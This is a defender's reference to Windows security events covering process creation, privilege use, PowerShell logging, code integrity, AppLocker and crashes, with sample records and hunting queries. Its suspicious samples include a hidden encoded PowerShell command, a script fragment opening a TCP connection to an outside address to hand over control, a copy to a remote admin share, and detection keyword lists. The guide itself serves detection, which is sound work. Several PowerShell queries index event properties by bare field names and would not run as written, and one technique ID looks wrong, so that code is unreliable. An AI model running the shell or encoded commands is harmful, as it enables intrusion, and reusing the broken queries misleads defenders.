# Programs and scripts

reviewed: 2026-12-27

## evt-4688
title: 4688: A new process has been created
ids: 4688, 4696
also: process creation, new process, command line, command line logging, process tree, parent process, child process, A primary token was assigned to process, process create
category: execution
attack: T1059
ms: 4688, 4696
links: evt-4689, evt-4624, sysmon-1, evt-ps-4104, attack-living-off-the-land-binaries, attack-malicious-documents-and-macros
source: Microsoft, adding the command line | https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/component-updates/command-line-process-auditing

A program was started. The record says which, by whom, what started it, and (once you turn it on) the full command.

Nearly everything an intruder does begins with a program. The parent is often the giveaway: Word has no reason to start PowerShell.

### Record
log: Security log, event 4688 | on the computer where it ran
SubjectUserName = r.lopez ~ r.lopez | Who started it. ! They only opened a document.
NewProcessName = C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE ~ C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | What was started. ! A tool that few people in an office ever use.
ParentProcessName = C:\Windows\explorer.exe ~ C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE | What started it. explorer.exe is the desktop, so somebody clicked. ! A Word document.
CommandLine = "EXCEL.EXE" "C:\Users\r.lopez\Documents\budget.xlsx" ~ powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand JABzAD0A… | The command, if you turned this on. ! A hidden window, and a command in code so that it cannot be read at a glance.
TokenElevationType = %%1938 | Whether it had administrator rights. The codes are in the list below.
NewProcessId = 0x1c90 | Its number, in hexadecimal. The programs that it starts carry this in ProcessId.

### Logged
Security | Process Creation
For CommandLine, also turn on "Include command line in process creation events", under Administrative Templates, System, Audit Process Creation. Commands can have passwords in them, so take care over who may read this log.

### Values
What TokenElevationType can say
%%1936 | Full rights, with nothing held back: a service, or the built-in Administrator.
%%1937 | "Run as administrator".
%%1938 | An administrator's rights were held back, or there were none to hold.

### Check
- Read the parent and the program together, and ask whether the one has any reason to start the other.
- Follow the numbers: find the 4688 whose NewProcessId is this one's ProcessId, and go back until you reach a person or a service.
- Look at the folder. Programs seldom belong in Temp, Downloads, Public or ProgramData.

### Normal
Thousands a day on each computer. Learn what your own software does, as management tools and updaters look very like attackers. 4696 belonged to old versions of Windows, and newer ones do not use it.

### Queries
```powershell Office starting something else, last 7 days (as administrator)
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688; StartTime=(Get-Date).AddDays(-7)} |
  ForEach-Object {
    $p = $_.Properties.Value
    [pscustomobject]@{
      Time=$_.TimeCreated; User=$p[SubjectUserName]; Parent=$p[ParentProcessName]
      Program=$p[NewProcessName]; Command=$p[CommandLine]
    }
  } |
  Where-Object { $_.Parent -match 'WINWORD|EXCEL|POWERPNT|OUTLOOK' -and $_.Program -match 'cmd|powershell|wscript|mshta|rundll32' }
```
```kql Microsoft Sentinel, Office starting something else
SecurityEvent
| where EventID == 4688
| where ParentProcessName has_any ("winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe")
| where Process in~ ("cmd.exe", "powershell.exe", "pwsh.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe")
| project TimeGenerated, Computer, Account, ParentProcessName, NewProcessName, CommandLine
```

## evt-4689
title: 4689: A process has exited
ids: 4689
also: process ended, process termination, process stopped, exit code
category: execution
ms: 4689
links: evt-4688, sysmon-5

A program ended. With 4688 it tells you how long the program ran, and with what result.

It earns its keep in two cases: a security program that ended when it should be running, and an unknown program whose life you want to measure.

### Record
log: Security log, event 4689 | on the computer where it ran
SubjectUserName = WS-0412$ ~ adm.wong | Whose program it was. ! A person, not Windows.
ProcessName = C:\Program Files\Backup\agent.exe ~ C:\Program Files\Backup\agent.exe | What ended. ! The backup program, an hour before the files were scrambled.
ProcessId = 0x1c90 | Its number. In 4688 the same number is in NewProcessId.
Status = 0x0 ~ 0x1 | The exit code. 0x0 is a normal end. ! 0x1 is common when something else stopped it.

### Logged
Security | Process Termination

### Check
- Match ProcessId with NewProcessId in 4688, on the same computer and since the last restart. Windows uses the numbers again.
- For a security or backup program, see what was started in the seconds before: taskkill, sc or net stop.
- Check whether it came back. Most services start again by themselves.

### Normal
As many as there are 4688s. Few teams collect it from every computer, as Sysmon 5 does the same job with an identifier that never repeats.

### Queries
```powershell How long each program ran, last hour (as administrator)
$start = @{}
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688,4689; StartTime=(Get-Date).AddHours(-1)} -Oldest |
  ForEach-Object {
    $x = @{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $x[$_.Name] = $_.'#text' }
    if ($_.Id -eq 4688) { $start[$x.NewProcessId] = $_.TimeCreated }
    elseif ($start[$x.ProcessId]) {
      [pscustomobject]@{ Program=$x.ProcessName; Seconds=[int]($_.TimeCreated - $start[$x.ProcessId]).TotalSeconds; Result=$x.Status }
    }
  }
```

## evt-4703
title: 4703: A program switched its rights on or off
ids: 4703
also: A token right was adjusted, A user right was adjusted, AdjustTokenPrivileges, SeDebugPrivilege enabled, token privileges
category: privilege
attack: T1134
ms: 4703
links: evt-4672, evt-4673, evt-4688, sysmon-10, attack-lsass-credential-dumping

A running program switched on a power that it had but was not using, such as reading other programs' memory.

Most powers are off until a program asks for them. Tools that steal passwords from memory turn on SeDebugPrivilege first, so this can come seconds before the theft.

### Record
log: Security log, event 4703 | on the computer where it ran
SubjectUserName = WS-0412$ ~ adm.wong | Whose program it is. ! A person.
ProcessName = C:\Windows\System32\svchost.exe ~ C:\Users\Public\up.exe | Which program. ! An unknown one, in a folder that anybody can write to.
EnabledPrivilegeList = SeAssignPrimaryTokenPrivilege ~ SeDebugPrivilege | What it switched on. ! The power to read any program's memory.
DisabledPrivilegeList = - | What it switched off.

### Logged
Security | Token Right Adjusted
Microsoft's own page lists it under Audit Authorization Policy Change, where older versions of Windows 10 put it.

### Check
- Look for SeDebugPrivilege, and list the programs that use it. The list should be short and dull.
- For a strange one, see whether lsass.exe was opened next, in Sysmon 10 or in your security software.
- Find how the program began, in 4688 with the same ProcessId.

### Normal
A great many, from svchost.exe and from management software. Collect it from the few computers that matter most, or filter it down to SeDebugPrivilege.

### Queries
```powershell Programs that switched on the debug right, last 24 hours (as administrator)
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4703; StartTime=(Get-Date).AddDays(-1)} |
  ForEach-Object {
    $p = $_.Properties.Value
    [pscustomobject]@{ User=$p[SubjectUserName]; Program=$p[ProcessName]; On=$p[EnabledPrivilegeList] }
  } | Where-Object On -match 'SeDebugPrivilege' | Group-Object User, Program | Select-Object Count, Name
```

## evt-4673
title: 4673 / 4674: A privileged service was called
ids: 4673, 4674
also: Sensitive Privilege Use, An operation was attempted on a privileged object, privilege use, SeDebugPrivilege, SeTcbPrivilege, SeLoadDriverPrivilege, privileged service, privileged service called
category: privilege
attack: T1134, T1068
ms: 4673, 4674
links: evt-4672, evt-4703, evt-4704, sysmon-6

A program used, or tried to use, one of the powerful rights: to act as Windows (4673), or to work on something protected (4674).

4672 says that somebody has the rights, and this says that they used one. The failures are the useful part: a program that asks for a power it does not have is worth a look.

### Record
log: Security log, event 4673 | on the computer where it ran
SubjectUserName = WS-0412$ ~ j.smith | Whose program it is. ! An ordinary user.
ProcessName = C:\Windows\System32\lsass.exe ~ C:\Users\j.smith\Downloads\tool.exe | Which program. ! Something they downloaded.
PrivilegeList = SeTcbPrivilege ~ SeLoadDriverPrivilege | Which right. ! Loading a driver, which puts code into the heart of Windows.
Service = LsaRegisterLogonProcess() ~ - | What it asked Windows to do. ! Not said. It asked the heart of Windows directly.

### Logged
Security | Sensitive Privilege Use, Non Sensitive Privilege Use
The first setting is the one to turn on. The second is very noisy.

### Check
- Keep to failures, from ordinary users, for SeDebugPrivilege, SeLoadDriverPrivilege and SeTcbPrivilege.
- Look at where the program is kept, and whether it is signed.
- If a driver was asked for, look for Sysmon 6 or a new service (7045) at the same moment.

### Normal
Very many. Browsers ask for rights that they do not have each time they start, and carry on without them. Turn it on for a few important servers and not everywhere.

### Queries
```powershell Refused, by program and right, last 24 hours (as administrator)
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4673; Keywords=0x10000000000000; StartTime=(Get-Date).AddDays(-1)} |
  ForEach-Object {
    $p = $_.Properties.Value
    [pscustomobject]@{ User=$p[SubjectUserName]; Program=$p[ProcessName]; Right=$p[PrivilegeList] }
  } | Group-Object User, Program, Right | Sort-Object Count -Descending | Select-Object Count, Name
```

## evt-ps-4104
title: PowerShell 4104: Script block logging
ids: 4104, 4105, 4106
also: Script Block Logging, PowerShell logging, Creating Scriptblock text, encoded command, obfuscation, deobfuscated, Invoke-Expression, iex, scriptblock 4104
category: execution, powershell
attack: T1059.001, T1027
links: evt-4103, evt-ps-400, evt-4688, attack-powershell-abuse
source: Microsoft, PowerShell logging | https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows?view=powershell-7.5
source: Microsoft, PowerShell for defenders | https://devblogs.microsoft.com/powershell/powershell-the-blue-team/

The text of a PowerShell script, written down at the moment that it ran.

A script that arrives scrambled has to be unscrambled before PowerShell can run it, and each layer is recorded. This is often the only place where you can read what an attacker really did.

### Record
log: PowerShell log, event 4104 | on the computer where it ran
ScriptBlockText = Get-ChildItem C:\Reports -Recurse ~ $c = New-Object Net.Sockets.TCPClient('203.0.113.44', 443) … | The script itself. ! It opens a connection to an address on the internet, and hands over the keyboard.
Path = C:\Scripts\report.ps1 ~ - | The file it came from. ! None. It was typed, or it came straight from the network.
ScriptBlockId = 8f0c1d52-6d0e-4d2b-9f55-3a1c7e2b9a10 | The same for every part of one script.
MessageNumber = 1 | Long scripts are cut into parts. This is which part, and MessageTotal is how many there are.

### Logged
Microsoft-Windows-PowerShell/Operational | Microsoft-Windows-PowerShell
Some scripts that look dangerous are kept, as warnings, without any setting. For the rest, turn on "Turn on PowerShell Script Block Logging" in group policy. PowerShell 7 has a log of its own, PowerShellCore/Operational. 4105 and 4106 mark the start and end of each script and are best left off.

### Check
- Put the parts together: take every record with the same ScriptBlockId, in order of MessageNumber.
- Look for addresses, for words such as FromBase64String and Invoke-Expression, and for a missing Path.
- Take ProcessId from the record's header to 4688, to see what started PowerShell.

### Normal
A lot, from management tools and from Windows. Many modules are long and look alarming. Group them by Path, and the regular ones soon stand out.

### Queries
```powershell What Windows itself found suspicious, last 30 days
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104; Level=3; StartTime=(Get-Date).AddDays(-30)} |
  ForEach-Object {
    $p = $_.Properties.Value
    [pscustomobject]@{ Time=$_.TimeCreated; File=$p[Path]; Script=$p[ScriptBlockText] }
  } | Format-List
```
```kql Microsoft Sentinel, if you collect the PowerShell log
Event
| where Source == "Microsoft-Windows-PowerShell" and EventID == 4104
| where RenderedDescription has_any ("FromBase64String", "Net.Sockets.TCPClient", "VirtualAlloc")
| project TimeGenerated, Computer, UserName, RenderedDescription
```

## evt-4103
title: PowerShell 4103: Module logging
ids: 4103, 4100
also: Module Logging, PowerShell pipeline logging, pipeline execution, CommandInvocation, ParameterBinding, cmdlet logging
category: execution, powershell
attack: T1059.001
links: evt-ps-4104, evt-ps-400, attack-powershell-abuse
source: Microsoft, PowerShell policy settings | https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings?view=powershell-5.1

Each PowerShell command as it ran, with the values it was given. 4100 is the same kind of record for an error.

4104 shows the script as it was written. This shows what the variables turned out to be: the real file name, the real address.

### Record
log: PowerShell log, event 4103 | on the computer where it ran
Payload = CommandInvocation(Get-ChildItem): "Get-ChildItem" ~ ParameterBinding(Copy-Item): name="Destination"; value="\\10.0.4.57\c$\Users\Public" | The command and its values. ! It copies a file on to another computer.
ContextInfo = Host Name = ConsoleHost … User = CORP\r.lopez ~ Host Name = ServerRemoteHost … User = CORP\adm.wong | Who, which program, and which script. ! ServerRemoteHost means that they came in from another computer.

### Logged
Microsoft-Windows-PowerShell/Operational | Microsoft-Windows-PowerShell
Off by default. Turn on "Turn on Module Logging" in group policy, and give it * for every module.

### Check
- Read ParameterBinding for file names, addresses and accounts.
- Look at Host Name inside ContextInfo. ConsoleHost is somebody at a window, and ServerRemoteHost is somebody coming in over the network.
- Use Script Name, also in ContextInfo, to go to the file or to the matching 4104.

### Normal
Even busier than 4104, as one script can leave thousands. Turn it on for servers and for administrators' computers first.

### Queries
```powershell Commands that came in over the network, last 24 hours
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4103; StartTime=(Get-Date).AddDays(-1)} |
  ForEach-Object {
    $p = $_.Properties.Value
    [pscustomobject]@{ Time=$_.TimeCreated; Context=$p[ContextInfo]; Command=$p[Payload] }
  } | Where-Object Context -match 'ServerRemoteHost' | Format-List
```

## evt-ps-400
title: PowerShell 400 / 403 / 600: PowerShell started or stopped
ids: 400, 403, 600, 800
also: Engine state is changed from None to Available, Windows PowerShell log, EngineVersion, HostApplication, PowerShell downgrade, PowerShell version 2
category: execution, powershell
attack: T1059.001, T1689
links: evt-ps-4104, evt-4103, evt-4688, attack-powershell-abuse
source: Microsoft, the older PowerShell log | https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_eventlogs?view=powershell-5.1
source: Microsoft, PowerShell 2.0 is being removed | https://support.microsoft.com/en-us/topic/powershell-2-0-removal-from-windows-fe6d1edc-2ed2-4c33-b297-afe82a64200a
source: Sigma, going back to an old PowerShell | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_classic/posh_pc_downgrade_attack.yml

PowerShell was opened (400) or closed (403). It is in an older log, and is kept on every computer without any setting.

HostApplication holds the whole command that opened it, so this works where command lines in 4688 were never turned on. It also shows somebody going back to version 2, which wrote no 4104 at all.

### Record
log: Windows PowerShell log, event 400 | on the computer where it ran
HostName = ConsoleHost | What was running it. ServerRemoteHost is somebody coming in over the network.
EngineVersion = 5.1.26100.4061 ~ 2.0 | The version. ! Version 2 keeps no record of scripts. Nobody needs it now.
HostApplication = powershell.exe -File C:\Scripts\report.ps1 ~ powershell.exe -Version 2 -EncodedCommand JABzAD0A… | The full command. ! An old version on purpose, and a command in code.
then: This log does not name its fields. These are lines in its text.

### Logged
Windows PowerShell | PowerShell
On by default.

### Values
What each number means
400 | Opened.
403 | Closed.
600 | A part of it was loaded. There are several of these for each 400.
800 | A command ran, with its details. Module logging has to be on.

### Check
- Search EngineVersion for anything that starts with 2.
- Read HostApplication for -EncodedCommand, and decode it on a safe computer. It is base64 of UTF-16 text.
- Compare the time with 4104. If there is a 400 and no 4104, ask why.

### Normal
Management tools and scheduled tasks open PowerShell all day. Version 2 has been taken out of Windows 11 and Server 2025 since the summer of 2025, so there it can no longer appear.

### Queries
```powershell Every way that PowerShell was opened, most common first
Get-WinEvent -FilterHashtable @{LogName='Windows PowerShell'; Id=400} |
  ForEach-Object { [regex]::Match($_.Message, 'HostApplication=(.*)').Groups[1].Value.Trim() } |
  Group-Object | Sort-Object Count -Descending | Select-Object Count, Name
```

## evt-3077
title: Code Integrity 3076 / 3077: A file was not trusted
ids: 3076, 3077, 3033, 3063, 3065, 3066, 3089, 3099, 3001, 3004, 3023
also: App Control for Business, WDAC, Windows Defender Application Control, code integrity policy, vulnerable driver blocklist, unsigned driver, LSA protection, signing level
category: execution, defense-evasion
attack: T1553, T1068
links: evt-applocker-8004, evt-7045, sysmon-6, attack-bootkit, attack-lsass-credential-dumping
source: Microsoft, App Control event numbers | https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/operations/event-id-explanations
source: Microsoft, the list of blocked drivers | https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/design/microsoft-recommended-driver-block-rules

Windows checked a program, a library or a driver against the rules about who may be trusted. 3077 blocked it, and 3076 would have done.

An intruder may bring an old driver with a known hole, to switch off your security software from below. A block here is one of the few signs of that.

### Record
log: CodeIntegrity log, event 3077 | on the computer where it was blocked
File Name = \Device\HarddiskVolume3\Tools\old-tool.exe ~ \Device\HarddiskVolume3\Windows\Temp\helper.sys | What was blocked. ! A driver, in a temporary folder.
Process Name = \Device\HarddiskVolume3\Windows\explorer.exe ~ System | What tried to load it. ! Windows itself, which is how a driver is loaded.
SHA256 Hash = 4a7d1ed4… | Its fingerprint, to look up elsewhere.
PolicyName = Staff PCs ~ Microsoft Windows Driver Policy | Which set of rules refused it. ! Microsoft's list of drivers that are known to be dangerous.

### Logged
Microsoft-Windows-CodeIntegrity/Operational | Microsoft-Windows-CodeIntegrity
On by default. 3076 and 3077 need a policy, and Windows 11 comes with one that blocks known bad drivers.

### Values
What each number means
3076 | Would have been blocked. The policy is only watching.
3077 | Blocked by a policy.
3033 | Not signed well enough to go into a protected program.
3063, 3065, 3066 | A plug-in did not meet the rules for protected programs. Look at these before you turn on LSA protection.
3089 | Who signed the file. It goes with the event beside it.
3099 | A policy was loaded. Its name is in here.
3001, 3004, 3023 | A driver was unsigned, had a bad signature, or did not meet the rules.

### Check
- For a .sys file, find who put it there: look for a new service (7045) or a new file in the minutes before.
- Look up the hash. Dangerous drivers are public knowledge.
- Watch for a 3099 that you did not plan. Somebody may have put a looser policy in place.

### Normal
3033 for browsers and printer software that try to load an odd plug-in, day after day. With a new policy, expect weeks of 3076 before you dare to enforce it.

### Queries
```powershell What was blocked, or would have been
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-CodeIntegrity/Operational'; Id=3076,3077} |
  ForEach-Object {
    $p = $_.Properties.Value
    [pscustomobject]@{ Time=$_.TimeCreated; Id=$_.Id; File=$p[File Name]; By=$p[Process Name] }
  } | Group-Object Id, File, By | Sort-Object Count -Descending | Select-Object Count, Name
```

## evt-applocker-8004
title: AppLocker 8003 / 8004: A program was not on the list
ids: 8002, 8003, 8004, 8005, 8006, 8007, 8001
also: AppLocker, was prevented from running, was allowed to run but would have been prevented from running, application allow list, application control
category: execution, defense-evasion
attack: T1204.002, T1218
links: evt-3077, evt-4688, attack-living-off-the-land-binaries
source: Microsoft, AppLocker in Event Viewer | https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker

AppLocker stopped a program that is not allowed here (8004), or noted that it would have (8003).

One block is usually a person trying something new. A run of them on one computer, with different names and folders, is somebody looking for a place that the rules forgot.

### Record
log: AppLocker log, event 8004 | on the computer where it was blocked
TargetUser = S-1-5-21-1004336348-1177238915-682003330-1604 | Who tried to run it.
FullFilePath = C:\Users\r.lopez\Downloads\ZoomInstaller.exe ~ C:\Users\Public\svchost.exe | What it was. ! It has the name of a part of Windows, but it is in the wrong folder.
Fqbn = O=ZOOM COMMUNICATIONS, INC., L=SAN JOSE, S=CALIFORNIA, C=US\ZOOM\ZOOMINSTALLER.EXE\… ~ - | Who signed it. ! Nobody.
RuleName = - | Which rule applied. A dash means that no rule allowed it.

### Logged
Microsoft-Windows-AppLocker/EXE and DLL | Microsoft-Windows-AppLocker
Off until you make rules, in group policy under Application Control Policies. Scripts and installers go to a second log, called MSI and Script.

### Values
What each number means
8002, 8005 | Allowed: a program, then a script or installer.
8003, 8006 | Would have been blocked. The rules are only watching.
8004, 8007 | Blocked.
8001 | A new set of rules was put in place.

### Check
- Read the folder before the name. Downloads is a person, and Public, Temp or ProgramData is more often a program.
- See what ran on that computer just after the last block. They may have found a way.
- Look for an 8001 that nobody planned.

### Normal
Installers for meeting software, and old tools that somebody brought with them. If a whole team is blocked by the same file, make a rule for it.

### Queries
```powershell What was blocked, by program
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-AppLocker/EXE and DLL'; Id=8003,8004} |
  ForEach-Object {
    $p = $_.Properties.Value
    [pscustomobject]@{ Id=$_.Id; File=$p[FullFilePath]; Signed=$p[Fqbn] }
  } | Group-Object Id, File, Signed | Sort-Object Count -Descending | Select-Object Count, Name
```

## evt-app-1000
title: Application 1000 / 1001 / 1002: A program crashed or froze
ids: 1000, 1001, 1002, 1026
also: Application Error, Windows Error Reporting, Application Hang, faulting application name, faulting module name, .NET Runtime, crash, exploit attempt
category: execution
attack: T1203, T1068
links: evt-4688, evt-7031, attack-lsass-credential-dumping, attack-web-shell
source: Microsoft, Windows Error Reporting | https://learn.microsoft.com/en-us/windows/win32/wer/using-wer

A program stopped because of a fault (1000), or stopped answering (1002). 1001 is the report that Windows made about it.

Programs crash by themselves every day. But an attack on a flaw often fails a few times before it works, and each failure is a crash in the same place.

### Record
log: Application log, event 1000 | on the computer where it crashed
AppName = Teams.exe ~ w3wp.exe | What crashed. ! The web server, which strangers can reach.
ModuleName = ntdll.dll ~ unknown | The part of it that was running. ! It was running something that is not a file at all.
ExceptionCode = c0000005 ~ c0000005 | What went wrong. c0000005 is touching memory that is not its own. ! The ninth time in two minutes, always at the same offset.
AppPath = C:\Program Files\WindowsApps\MSTeams\Teams.exe ~ C:\Windows\System32\inetsrv\w3wp.exe | Where the program is kept. ! The right place. The program is real, and something sent to it made it fall over.
FaultingOffset = 0000000000063a10 | The exact place in the module.

### Logged
Application | Application Error
On by default.

### Values
What each number means
1000 | It crashed.
1001 | The report. It says where the memory dump is, if one was kept.
1002 | It froze, and was closed.
1026 | A .NET program crashed, with the list of what it was doing.

### Check
- Look at the program first. A browser means little, and a web server, lsass.exe or a security program means more.
- Count crashes with the same module and offset. The same place, many times in a few minutes, is worth a proper look.
- See what the program started just after the last one, in 4688.

### Normal
Every computer has some, most of them the same two or three programs. A crash of lsass.exe also restarts the computer.

### Queries
```powershell What crashes here, and where in it, last 30 days
Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Application Error'; Id=1000; StartTime=(Get-Date).AddDays(-30)} |
  ForEach-Object {
    $p = $_.Properties.Value
    [pscustomobject]@{ App=$p[AppName]; Module=$p[ModuleName]; Code=$p[ExceptionCode]; Offset=$p[FaultingOffset] }
  } | Group-Object App, Module, Code, Offset | Sort-Object Count -Descending | Select-Object Count, Name
```
